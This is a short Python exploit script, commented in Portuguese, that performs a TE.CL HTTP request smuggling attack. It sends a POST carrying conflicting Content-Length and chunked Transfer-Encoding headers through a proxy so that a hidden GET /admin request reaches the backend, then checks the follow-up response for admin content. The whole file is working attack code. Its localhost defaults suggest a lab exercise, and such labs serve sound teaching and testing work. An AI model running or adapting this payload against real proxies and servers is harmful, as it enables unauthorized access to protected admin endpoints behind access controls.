#!/usr/bin/env python3
"""
Exploit TE.CL via proxy.

Envia payload ao proxy (que prioriza TE) para smugglar uma requisição
GET /admin no backend (que prioriza CL).

Uso: python3 smuggle_tecl.py [host] [porta_proxy]
"""

import socket
import sys
import time


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 8080

    smuggled = b"GET /admin HTTP/1.1\r\nHost: localhost\r\nX-Smuggled: true\r\n\r\n"
    chunk_hex = format(len(smuggled), 'x').encode()
    chunked_body = chunk_hex + b"\r\n" + smuggled + b"\r\n" + b"0\r\n\r\n"
    cl = len(chunk_hex) + 2

    payload = (
        b"POST / HTTP/1.1\r\n"
        b"Host: localhost\r\n"
        b"Content-Type: application/x-www-form-urlencoded\r\n"
        b"Content-Length: " + str(cl).encode() + b"\r\n"
        b"Transfer-Encoding: chunked\r\n"
        b"\r\n"
        + chunked_body
    )

    print(f"[*] Alvo: {host}:{port} (proxy)")
    print(f"[*] CL={cl}, body_real={len(chunked_body)}, smuggled=GET /admin")

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(5)
    sock.connect((host, port))
    sock.sendall(payload)
    time.sleep(0.5)

    try:
        resp1 = sock.recv(4096)
        print(f"[*] Resp 1: {resp1.split(b'\\r\\n')[0].decode()}")
    except socket.timeout:
        print("[-] Timeout resp 1")
        sock.close()
        return

    # Segunda requisição — backend já tem GET /admin no buffer
    sock.sendall(b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n")
    time.sleep(0.5)

    try:
        resp2 = sock.recv(4096)
        body = resp2[resp2.find(b"\r\n\r\n")+4:].decode().strip()
        print(f"[*] Resp 2: {body}")
        if "ADMIN" in body.upper():
            print("[+] SMUGGLING VIA PROXY CONFIRMADO")
    except socket.timeout:
        print("[-] Timeout resp 2")

    sock.close()


if __name__ == "__main__":
    main()
